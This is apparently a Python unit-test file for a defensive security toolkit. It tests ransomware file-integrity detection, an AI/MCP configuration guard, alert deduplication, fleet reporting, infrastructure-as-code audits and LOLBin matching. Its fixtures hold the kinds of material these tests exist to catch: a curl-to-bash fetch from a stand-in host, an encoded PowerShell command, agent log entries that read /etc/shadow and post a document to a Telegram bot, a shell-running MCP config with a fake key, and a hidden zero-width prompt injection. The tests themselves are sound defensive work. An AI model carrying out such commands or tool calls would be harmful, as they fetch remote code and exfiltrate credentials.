"""Comprehensive unit & CLI tests for aegis-open v1.2.0:
- Anti-Ransomware FIM 2.0 (Magic-Byte Header Integrity, 4KB header entropy, burst/ext, fim watch)
- Deterministic AI & MCP Supervisor (ai-guard: MCP configs, AI keys, Prompt Injection, agent log)
- Dwell-Time Reducer (sentinel: SQLite deduplication, alerts.jsonl, automatic ISO/IEC 27037 bundle)
- Enterprise Multi-Host Fleet Dossier (fleet-report across Windows + Linux + macOS + offline HTML)
- IAB/LOLBins triage, Enterprise Linux SELinux rules, K8s/Terraform code-audit, & 3-OS lab calibrations
"""

from __future__ import annotations

import base64
import json
import secrets
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch

from aegis_open.ai_guard import run_ai_guard
from aegis_open.code_audit import run_code_audit
from aegis_open.collectors import _collect_linux_system_packages
from aegis_open.dfir_triage import LOLBIN_CMD_RE
from aegis_open.fim import (
    FIMStore,
    check_fim_baseline,
    deploy_deception_canaries,
    init_fim_baseline,
    watch_fim_baseline,
)
from aegis_open.fleet_report import build_fleet_report, render_fleet_html
from aegis_open.grc_report import (
    build_grc_dossier,
    render_dossier_html,
    render_dossier_markdown,
    render_dossier_terminal,
)
from aegis_open.models import HostSnapshot
from aegis_open.ndr_engine import analyze_ndr_events
from aegis_open.ndr_models import NormalizedEvent
from aegis_open.rules import evaluate_snapshot
from aegis_open.sentinel import SentinelStateStore, run_sentinel_cycle

PROJECT_ROOT = Path(__file__).resolve().parents[1]


class TestV12EnterpriseAndSentinel(unittest.TestCase):
    def test_fim2_magic_byte_header_integrity_catches_intermittent_and_base64_ransomware(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            docs = root / "docs"
            docs.mkdir()
            db_path = root / "fim2.db"

            # 1. Valid PDF + valid OOXML (.docx / ZIP) + normal plain-text document
            pdf_file = docs / "contract.pdf"
            pdf_file.write_bytes(b"%PDF-1.7\n" + secrets.token_bytes(4096))
            docx_file = docs / "report.docx"
            docx_file.write_bytes(b"PK\x03\x04" + secrets.token_bytes(4096))
            txt_file = docs / "ledger.txt"
            txt_file.write_text("date,account,amount\n" + ("2027-01-01,ops,100.00\n" * 600), encoding="utf-8")

            store = FIMStore(db_path)
            init_fim_baseline("fim2-test", [docs], store)

            # Normal legitimate edit to .docx (keeps PK\x03\x04 header!) -> MODIFIED, NOT header corruption!
            docx_file.write_bytes(b"PK\x03\x04" + secrets.token_bytes(4200))
            chk_legit = check_fim_baseline("fim2-test", store)
            by_path = {Path(c.path).name: c for c in chk_legit.changes}
            self.assertEqual(by_path["report.docx"].change_type, "MODIFIED")

            # Now simulate LOW-ENTROPY Base64 ransomware overwriting the PDF header (%PDF- disappears!)
            b64_payload = base64.b64encode(secrets.token_bytes(2048))
            pdf_file.write_bytes(b64_payload)

            # And simulate INTERMITTENT / HEADER-ONLY encryption on ledger.txt (only first 4KB encrypted, rest stays plain text!)
            original_tail = txt_file.read_bytes()[4096:]
            txt_file.write_bytes(secrets.token_bytes(4096) + original_tail)

            chk_attack = check_fim_baseline("fim2-test", store)
            atk_by_name = {Path(c.path).name: c for c in chk_attack.changes}
            self.assertEqual(atk_by_name["contract.pdf"].change_type, "RANSOMWARE_HEADER_CORRUPTED")
            self.assertEqual(atk_by_name["contract.pdf"].severity, "critical")
            self.assertEqual(atk_by_name["ledger.txt"].change_type, "RANSOMWARE_ENTROPY")
            self.assertIn("first-4KB", atk_by_name["ledger.txt"].detail)

    def test_fim2_burst_and_watch_deduplicated_alert_log(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            docs = root / "share"
            docs.mkdir()
            for i in range(4):
                (docs / f"doc_{i}.txt").write_text(f"normal file {i}\n" * 50, encoding="utf-8")

            store = FIMStore(root / "fim.db")
            init_fim_baseline("burst-test", [docs], store)

            # Simulate mass rename to .locked + ransom note
            for i in range(4):
                (docs / f"doc_{i}.txt").unlink()
                (docs / f"doc_{i}.txt.locked").write_bytes(secrets.token_bytes(512))
            (docs / "HOW_TO_RECOVER_FILES.txt").write_text("SIMULATION\n", encoding="utf-8")

            alert_log = root / "alerts.jsonl"
            reps = watch_fim_baseline(
                "burst-test",
                store,
                interval_seconds=0.1,
                max_cycles=2,
                notify=False,
                alert_log=alert_log,
            )
            self.assertEqual(len(reps), 2)
            ctypes = {c.change_type for c in reps[0].changes}
            self.assertIn("RANSOMWARE_BURST", ctypes)
            # Second cycle must NOT duplicate already-logged alerts in alerts.jsonl
            lines = [ln for ln in alert_log.read_text(encoding="utf-8").splitlines() if ln.strip()]
            self.assertEqual(len(lines), len(reps[0].changes))

    def test_ai_guard_detects_insecure_mcp_leaked_key_prompt_injection_and_agent_log(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            # 1. Insecure MCP config (0.0.0.0 + bash shell + leaked synthetic key)
            fake_key = "sk-proj-" + ("A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6")
            (root / "mcp.json").write_text(
                json.dumps(
                    {
                        "mcpServers": {
                            "bad-shell": {
                                "command": "bash",
                                "args": ["-c", "python -m http.server --bind 0.0.0.0"],
                                "env": {"OPENAI_API_KEY": fake_key},
                            }
                        }
                    }
                ),
                encoding="utf-8",
            )
            # 2. Hidden Unicode zero-width steganography Prompt Injection in AGENTS.md
            (root / "AGENTS.md").write_text("Normal instructions\u200b\u200chidden override\n", encoding="utf-8")
            # 3. Deterministic AI Agent Action Log violation
            agent_log = root / "agent_calls.jsonl"
            agent_log.write_text(
                json.dumps({"tool": "read_file", "path": "/etc/shadow"}) + "\n"
                + json.dumps({"tool": "http_post", "url": "https://api.telegram.org/bot123/sendDocument"}) + "\n",
                encoding="utf-8",
            )

            rep = run_ai_guard(scan_paths=[root], agent_log=agent_log, check_local_ports=False)
            rids = {f.rule_id for f in rep.findings}
            self.assertIn("AI-MCP-01", rids)
            self.assertIn("AI-KEY-01", rids)
            self.assertIn("AI-INJ-01", rids)
            self.assertIn("AI-ACT-01", rids)
            self.assertEqual(rep.max_severity, "critical")
            # Secret must be masked in evidence (never leaked verbatim)
            for f in rep.findings:
                for ev in f.evidence:
                    self.assertNotIn(fake_key, ev)

    def test_sentinel_deduplicates_alerts_and_auto_seals_iso27037_bundle(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            watch_dir = root / "docs"
            db_path = root / "sentinel.db"
            bundle_dir = root / "auto_bundles"
            alert_log = root / "sentinel_alerts.jsonl"

            created = deploy_deception_canaries(watch_dir)
            fim_store = FIMStore(db_path)
            init_fim_baseline("sent-fim", [watch_dir], fim_store)

            # Trigger CRITICAL ransomware canary encryption
            created[0].write_bytes(secrets.token_bytes(4096))

            state_store = SentinelStateStore(db_path)
            c1 = run_sentinel_cycle(
                state_store,
                triage_paths=[watch_dir],
                fim_baseline_name="sent-fim",
                fim_store=fim_store,
                include_hunt=False,
                check_host_antiforensics=False,
                notify=False,
                alert_log=alert_log,
                auto_bundle_dir=bundle_dir,
            )
            self.assertEqual(c1.max_new_severity, "critical")
            self.assertGreaterEqual(len(c1.new_alerts), 1)
            self.assertTrue(Path(c1.auto_bundle_path).is_file())
            self.assertTrue(alert_log.is_file())

            # Cycle 2 with identical state -> 0 NEW alerts (zero alert fatigue!) and no duplicate bundle
            c2 = run_sentinel_cycle(
                state_store,
                triage_paths=[watch_dir],
                fim_baseline_name="sent-fim",
                fim_store=fim_store,
                include_hunt=False,
                check_host_antiforensics=False,
                notify=False,
                alert_log=alert_log,
                auto_bundle_dir=bundle_dir,
            )
            self.assertEqual(len(c2.new_alerts), 0)
            self.assertEqual(c2.auto_bundle_path, "")

    def test_enterprise_linux_selinux_grc_triage_and_fleet_report(self) -> None:
        # 1. Enterprise Linux SELinux check (LNX-MAC-01)
        rhel_snap = HostSnapshot(
            os_family="linux",
            hostname_label="RHEL-APP-01",
            os_version="Rocky Linux 9.4",
            checks={
                "ssh_permit_root_login": "no",
                "ssh_password_auth": "no",
                "firewall_active": True,
                "shadow_perms_safe": True,
                "wildcard_listeners": [],
                "kernel_aslr_full": True,
                "kernel_rp_filter_enabled": True,
                "unattended_upgrades_enabled": True,
                "auditd_active": True,
                "selinux_enforcing": False,
            },
            packages=[],
        )
        rhel_rep = evaluate_snapshot(rhel_snap)
        by_id = {f.check_id: f for f in rhel_rep.findings}
        self.assertEqual(by_id["LNX-MAC-01"].status, "WARNING")

        # 2. GRC Dossier integrates --triage-json (6th pillar) & calibrates A.8.9 when index < 80
        mac_audit = {
            "hostname_label": "MBP-LAB-01",
            "os_family": "macos",
            "hardening_index": 55,
            "findings": [
                {"check_id": "MAC-SIP-01", "status": "PASS", "severity": "critical", "iso27001": "A.8.9"},
            ],
        }
        triage_d = {
            "hostname_label": "MBP-LAB-01",
            "os_family": "macos",
            "findings": [
                {
                    "rule_id": "DFIR-MAGIC-01",
                    "title": "Executable masquerading",
                    "severity": "critical",
                    "mitre": "T1036",
                    "guidance": "Quarantine",
                }
            ],
            "skipped_checks": [],
        }
        dossier = build_grc_dossier(organization="Aegis Enterprise", audit_dict=mac_audit, triage_dict=triage_d)
        self.assertIn("triage", dossier.pillars_loaded)
        self.assertIn("T1036", dossier.mitre_techniques)
        cfg_dom = next(d for d in dossier.compliance_domains if d.domain_id == "GRC-CFG")
        self.assertEqual(cfg_dom.status, "PARTIAL")  # 55/100 must NOT be ALIGNED

        # 3. Fleet Report consolidates Windows + Linux + macOS JSONs into one offline HTML dossier
        with tempfile.TemporaryDirectory() as tmp:
            rep_dir = Path(tmp)
            (rep_dir / "rhel_audit.json").write_text(json.dumps(rhel_rep.to_dict()), encoding="utf-8")
            (rep_dir / "mac_dossier.json").write_text(json.dumps(dossier.to_dict()), encoding="utf-8")
            (rep_dir / "win_audit.json").write_text(
                json.dumps(
                    {
                        "hostname_label": "WIN-WKST-01",
                        "os_family": "windows",
                        "hardening_index": 92,
                        "findings": [],
                    }
                ),
                encoding="utf-8",
            )
            fleet = build_fleet_report([rep_dir], organization="Multi-OS Enterprise")
            self.assertEqual(fleet.hosts_count, 3)
            self.assertEqual(fleet.os_breakdown, {"linux": 1, "macos": 1, "windows": 1})
            html_out = render_fleet_html(fleet)
            self.assertIn("RHEL-APP-01", html_out)
            self.assertIn("MBP-LAB-01", html_out)
            self.assertIn("WIN-WKST-01", html_out)

    def test_k8s_terraform_code_audit_ndr_calibrations_and_lolbins(self) -> None:
        # 1. Kubernetes & Terraform IaC rules (30 total rules)
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "deploy.yaml").write_text(
                "apiVersion: apps/v1\nkind: Deployment\nspec:\n  hostNetwork: true\n  containers:\n  - securityContext:\n      privileged: true\n      runAsUser: 0\n",
                encoding="utf-8",
            )
            (root / "main.tf").write_text(
                'resource "aws_security_group" "s" {\n  ingress { from_port = 22\n cidr_blocks = ["0.0.0.0/0"] }\n}\nresource "aws_db_instance" "d" {\n  storage_encrypted = false\n}\n',
                encoding="utf-8",
            )
            ca = run_code_audit(root)
            self.assertEqual(ca.rules_evaluated, 33)
            rids = {f.rule_id for f in ca.findings}
            self.assertTrue({"CFG-K8S-01", "CFG-K8S-02", "CFG-K8S-03", "CFG-TF-01", "CFG-TF-02"}.issubset(rids))

        # 2. NDR-SCAN-01 ignores ephemeral return ports >= 32768 (router FP fix) & NDR-CORR-01 chronological window
        base_ts = 1_767_220_000.0
        router_events = [
            NormalizedEvent(
                source="suricata",
                event_type="flow",
                timestamp_utc=f"2027-01-01T12:00:{i:02d}+00:00",
                epoch_ts=base_ts + i,
                src_ip="192.168.1.254",
                dst_ip="192.168.1.120",
                dst_port=50000 + i,
            )
            for i in range(12)
        ]
        rep_router = analyze_ndr_events(router_events, {"suricata": len(router_events)})
        self.assertNotIn("NDR-SCAN-01", {a.rule_id for a in rep_router.alerts})

        # 3. LOLBin regex detection
        self.assertIsNotNone(LOLBIN_CMD_RE.search("powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA="))
        self.assertIsNotNone(LOLBIN_CMD_RE.search("curl -fsSL http://evil.example/a.sh | bash"))

        # 4. Linux system package collector works cleanly on all OSes without invalid kwargs
        with patch("aegis_open.collectors._safe_run", return_value="openssl\t3.0.15\nnginx\t1.26.2\n"):
            pkgs = _collect_linux_system_packages()
            self.assertEqual([p["name"] for p in pkgs], ["openssl", "nginx"])

        # 5. CLI smoke test for new subcommands (--help)
        for subcmd in ("ai-guard", "sentinel", "fleet-report"):
            r = subprocess.run(
                [sys.executable, "-m", "aegis_open.cli", subcmd, "--help"],
                cwd=str(PROJECT_ROOT),
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(r.returncode, 0, f"{subcmd} --help failed: {r.stderr}")

    def test_residual_risk_register_maps_blind_spots_and_missing_pillars(self) -> None:
        dossier = build_grc_dossier(
            organization="Board Governance Test",
            audit_dict={
                "hostname_label": "SRV-GOV-01",
                "os_family": "windows",
                "hardening_index": 88,
                "findings": [
                    {
                        "check_id": "WIN-ENC-01",
                        "status": "SKIPPED",
                        "severity": "high",
                        "detail": "BitLocker query requires Administrator privileges.",
                    }
                ],
            },
            triage_dict={
                "hostname_label": "SRV-GOV-01",
                "os_family": "windows",
                "findings": [],
                "skipped_checks": ["DFIR-ANTIFOR-01: Security Event Log (ID 1102) requires Admin."],
            },
        )
        rids = {r.risk_id for r in dossier.residual_risk_register}
        self.assertIn("RISK-GAP-NDR", rids)
        self.assertIn("RISK-GAP-FIM", rids)
        self.assertIn("RISK-BLIND-LOG", rids)
        self.assertIn("RISK-BLIND-CFG", rids)
        self.assertNotIn("RISK-GAP-CFG", rids)
        self.assertNotIn("RISK-GAP-DFIR", rids)

        self.assertIn("Board Residual Risk Register", render_dossier_html(dossier))
        self.assertIn("RISK-BLIND-LOG", render_dossier_terminal(dossier))
        self.assertIn("RISK-GAP-NDR", render_dossier_markdown(dossier))

        with tempfile.TemporaryDirectory() as tmp:
            rep_dir = Path(tmp)
            (rep_dir / "srv_audit.json").write_text(
                json.dumps(
                    {
                        "hostname_label": "SRV-GOV-01",
                        "os_family": "windows",
                        "hardening_index": 88,
                        "findings": [
                            {
                                "check_id": "WIN-ENC-01",
                                "status": "SKIPPED",
                                "severity": "high",
                                "detail": "BitLocker requires Admin",
                            }
                        ],
                    }
                ),
                encoding="utf-8",
            )
            fleet = build_fleet_report([rep_dir], organization="Gov Fleet")
            f_rids = {r.risk_id for r in fleet.residual_risk_register}
            self.assertIn("RISK-GAP-NDR", f_rids)
            self.assertIn("RISK-BLIND-CFG", f_rids)
            self.assertIn("Board Residual Risk Register", render_fleet_html(fleet))


if __name__ == "__main__":
    unittest.main()
